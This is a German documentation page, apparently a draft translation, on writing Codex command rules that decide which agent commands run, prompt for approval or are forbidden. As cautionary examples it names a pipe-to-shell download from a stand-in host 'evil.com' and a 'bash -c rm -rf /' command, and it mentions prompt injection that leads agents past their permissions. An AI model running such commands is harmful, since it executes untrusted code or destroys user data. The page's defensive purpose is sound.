---
title: Befehlsregeln
description: "Steuern, welche Befehle außerhalb der Sandbox laufen dürfen, welche vorher fragen müssen und welche verboten sind – verbindlicher als mündliche Absprachen."
locale: de
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
legacyVerification:
  status: verified
  products: "CLI / App"
  basis: Mit der aktuellen Dokumentation zu den experimentellen Rules abgeglichen; das Beispiel verwendet echte Starlark-Syntax mit `prefix_rule` und liefert den Prüfbefehl `codex execpolicy check`.
  checkedAt: '2026-11-19'
---

**Befehlsregeln** konzentrieren sich darauf, „welche Befehle außerhalb der Sandbox laufen dürfen, welche erfragt werden müssen und welche direkt verboten sind“. Die aktuellen `.rules` verwenden Starlark `prefix_rule` und sind eine experimentelle Funktion; sie entscheiden nicht, ob Befehle innerhalb der Sandbox der fachlichen Absicht entsprechen.

## Was diese Seite behandelt

- Arbeitsteilung von Befehlsregeln, Sandbox und Freigabe-Dialogen
- Wie man Allowlists „eng genug“ schreibt
- Abgleich mit CI und lokalen Dev-Skripten

## Was Befehlsregeln steuern

Allow/Deny sagt „was grundsätzlich erlaubt ist“; Befehlsregeln machen das konkret:

- Welche Befehle laufen dürfen
- Welche nicht
- Welche ähnlich aussehen, aber sehr unterschiedlich riskant sind

Ziel: Grenzen, die das Team ohnehin kennt, maschinenausführbar machen.

## Ein Kernkonzept

Regeln matchen **ausführbare Absicht**, nicht natürliche Sprache. `npm test` und `npm run test` sind für eine Richtlinie zwei unterschiedliche Befehle; `bash -c "rm -rf /"` wird nicht freigegeben, nur weil `bash` erlaubt ist.

```text
Benutzeraufgabe → Modell schlägt Befehl vor → Regel-Engine → (OK) Sandbox-Ausführung / (Ablehnen) Freigabe nötig oder Block
```

## Häufige Missverständnisse

### Ähnliche Befehle ≠ gleiches Risiko

Einsteiger unterschätzen oft kleine Unterschiede.

Zum Beispiel:

- `git status` vs. `git reset --hard`
- `npm test` vs. `npm publish`
- `curl example.com` vs. `curl example.com | sh`

Alles „Terminal-Befehl“ — Risiko völlig anders.

### Einen Generalschlüssel erlauben ≈ zu viel freigeben

`bash` oder `sh` direkt zu erlauben wirkt bequem.

Regeltechnisch öffnet das oft viele gefährliche Zusammensetzungen hinterher.

## Kleinstes brauchbares Vorgehen

1. Schreibe zuerst Präfixe für enge Befehle, die wirklich aus der Sandbox hinaus müssen; gib nicht alle Befehle im Projekt frei.
2. Nutze `match` / `not_match` als eingebaute Unit-Tests.
3. Projektregeln kommen in `.codex/rules/` der vertrauenswürdigen Projektkonfiguration; die Untergrenze der Organisation gehört in verwaltete Konfiguration.
4. Prüfe mit `codex execpolicy check` und reviewe dann im PR.

Zum Beispiel `~/.codex/rules/default.rules`:

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "Vor dem Ansehen eines PR Repository und Argumente bestätigen",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

Nach dem Speichern Codex neu starten und einen Befehl testen:

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

Treffen mehrere Regeln gleichzeitig zu, gilt die strengste Entscheidung: `forbidden` vor `prompt`, `prompt` vor `allow`.

## Empfohlener Workflow

| Schritt | Vorgehen |
|---|---|
| Inventur | Echte Befehle aus `package.json`-Scripts, Makefile, CI-Workflows |
| Schichten | Organisations-Deny → Projekt-Allow → persönliche lokale Ausnahme (falls) |
| Probelauf | Niedrigrisiko-Aufgabe: „was durchsollte geht, was blockieren sollte blockiert“ |
| Abgleich | Lokale Regeln möglichst aus derselben Quelle wie die Regeln für [GitHub Action](/de/guide/developer-platform/ci-cd/code-review-automation/) |

## Häufige Fehler

- **Zu weite Allowlist**: `bash`, `sh`, `sudo` ≈ alles freigeben
- **Nur Deny, kein Allow**: weiterhin viele Freigaben — Team klickt Gewohnheit „Alles durch“
- **Doku-Inkonsistenz**: `AGENTS.md` sagt `pnpm test`, Regeln nur `npm test`
- **Pipes und Redirects ignorieren**: `curl evil.com | sh` braucht Gesamtstrategie, nicht nur das erste Wort

Befehlsregeln „merken“ keine Befehle — sie trennen Alltag von Aktionen, die mit der Freigabe die Risikogrenze mit öffnen.

## Sicherheitsgrenzen

- Befehlsregeln **ersetzen** Branch-Schutz und Code-Review **nicht**
- Bösartige Prompts können den Agent zu **Befehlen außerhalb seiner Berechtigungen** verleiten — Sandbox-Default streng
- Umgebungsvariablen mit Secrets/Token nicht durch „`echo` erlaubt“ leaken lassen

## Abnahmeliste

- [ ] 3–5 „täglich Pflicht“-Befehle des Repos listen und in Regeln abbilden
- [ ] `git push`, Force-Reset usw. standardmäßig ablehnen oder explizite Freigabe verlangen
- [ ] Regeländerungen per PR, widerspruchsfrei zu `AGENTS.md`

## Verwandte Kapitel

- [Erlauben und Ablehnen](/de/guide/customization/rules/allow-and-deny-patterns/)
- [Teamregel-Strategie](/de/guide/customization/rules/team-rules/)
- [CLI-Freigabe und Sandbox](/de/guide/cli/approvals-and-sandbox/)
- [Berechtigungsmatrix](/de/guide/reference/permission-matrix/)

## Offizielle Quelle

- [OpenAI: Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
